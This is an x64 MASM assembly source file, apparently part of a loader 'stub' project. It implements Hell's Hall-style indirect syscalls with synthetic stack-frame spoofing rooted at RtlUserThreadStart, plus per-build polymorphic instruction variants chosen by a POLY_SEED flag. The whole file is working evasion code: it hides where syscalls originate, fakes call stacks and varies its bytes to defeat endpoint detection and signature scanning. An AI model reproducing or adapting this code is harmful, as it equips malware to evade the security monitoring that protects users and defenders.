; ==========================================================================
;  HellsHall.asm – Indirect syscall dispatcher with per-call randomized
;  Synthetic-frame stack spoofing: gadget chain + RtlUserThreadStart root.
;  This is not SilentMoonwalk's RtlVirtualUnwind/CONTEXT/NtContinue technique.
;
;  POLY_SEED (0..19) is passed by Stub.vcxproj. It selects semantically
;  equivalent instruction shapes so the dispatcher bytes differ per binary;
;  the ABI (registers, stack layout, synthetic-stack offsets) is unchanged.
; ==========================================================================

IFNDEF POLY_SEED
POLY_SEED EQU 0
ENDIF

.data
    g_SSN        DWORD 0
    g_Trampoline QWORD 0
    g_SpoofEnabled DWORD 0

    ALIGN 16
    g_SpoofSyntheticStack QWORD 32 DUP(0) ; active synthetic stack
    g_SpoofSavedRsp QWORD 0               ; RSP before pivot (after pushes)

.code
PUBLIC SetSyscallParams
PUBLIC HellsHallSyscall
PUBLIC g_SpoofEnabled
PUBLIC g_SpoofSyntheticStack
PUBLIC g_SpoofSavedRsp

; C helper that picks a random config and copies it into g_SpoofSyntheticStack.
; Uses C calling convention — avoids MASM LEA encoding issues with EXTERN data.
EXTERN StackSpoof_CopyRandomConfig:PROC

SetSyscallParams PROC
IF (POLY_SEED AND 1)
    mov [g_Trampoline], rdx
    mov [g_SSN], ecx
    nop
ELSE
    mov [g_SSN], ecx
    mov [g_Trampoline], rdx
ENDIF
    ret
SetSyscallParams ENDP

HellsHallSyscall PROC
IF (POLY_SEED AND 2)
      cmp [g_SpoofEnabled], 0
      je  NonSpoofPath
      jmp SpoofPath
ELSE
      cmp [g_SpoofEnabled], 0
      jne SpoofPath
ENDIF

  NonSpoofPath:
      mov eax, [g_SSN]
      mov r11, [g_Trampoline]
      mov r10, rcx
      jmp r11

  SpoofPath:
      push rbx

      ; Save volatile regs holding syscall args — C ABI may clobber them.
IF (POLY_SEED AND 4)
      push r9
      push r8
      push rdx
      push rcx
ELSE
      push rcx
      push rdx
      push r8
      push r9
ENDIF
      sub  rsp, 20h            ; shadow space (5 pushes → RSP 16-byte aligned here)
      call StackSpoof_CopyRandomConfig
      add  rsp, 20h
IF (POLY_SEED AND 4)
      pop  rcx
      pop  rdx
      pop  r8
      pop  r9
ELSE
      pop  r9
      pop  r8
      pop  rdx
      pop  rcx
ENDIF
      ; RSP is now entry_RSP - 8 (only push rbx above); arg offsets unchanged.

      ; Forward stack-based args (5..10)
IF (POLY_SEED AND 8)
      mov  rax, [rsp + 58h]
      mov  qword ptr [g_SpoofSyntheticStack + 50h], rax
      mov  rax, [rsp + 50h]
      mov  qword ptr [g_SpoofSyntheticStack + 48h], rax
      mov  rax, [rsp + 48h]
      mov  qword ptr [g_SpoofSyntheticStack + 40h], rax
      mov  rax, [rsp + 40h]
      mov  qword ptr [g_SpoofSyntheticStack + 38h], rax
      mov  rax, [rsp + 38h]
      mov  qword ptr [g_SpoofSyntheticStack + 30h], rax
      mov  rax, [rsp + 30h]
      mov  qword ptr [g_SpoofSyntheticStack + 28h], rax
ELSE
      mov  rax, [rsp + 30h]
      mov  qword ptr [g_SpoofSyntheticStack + 28h], rax
      mov  rax, [rsp + 38h]
      mov  qword ptr [g_SpoofSyntheticStack + 30h], rax
      mov  rax, [rsp + 40h]
      mov  qword ptr [g_SpoofSyntheticStack + 38h], rax
      mov  rax, [rsp + 48h]
      mov  qword ptr [g_SpoofSyntheticStack + 40h], rax
      mov  rax, [rsp + 50h]
      mov  qword ptr [g_SpoofSyntheticStack + 48h], rax
      mov  rax, [rsp + 58h]
      mov  qword ptr [g_SpoofSyntheticStack + 50h], rax
ENDIF

IF (POLY_SEED AND 16)
      nop
ENDIF
      lea  rbx, AfterJmpPoint
      mov  [g_SpoofSavedRsp], rsp
      lea  rsp, g_SpoofSyntheticStack

      mov  eax, [g_SSN]
      mov  r11, [g_Trampoline]
      mov  r10, rcx
      jmp  r11

  AfterJmpPoint:
      mov  rsp, [g_SpoofSavedRsp]
      pop  rbx
      ret

  HellsHallSyscall ENDP

  END
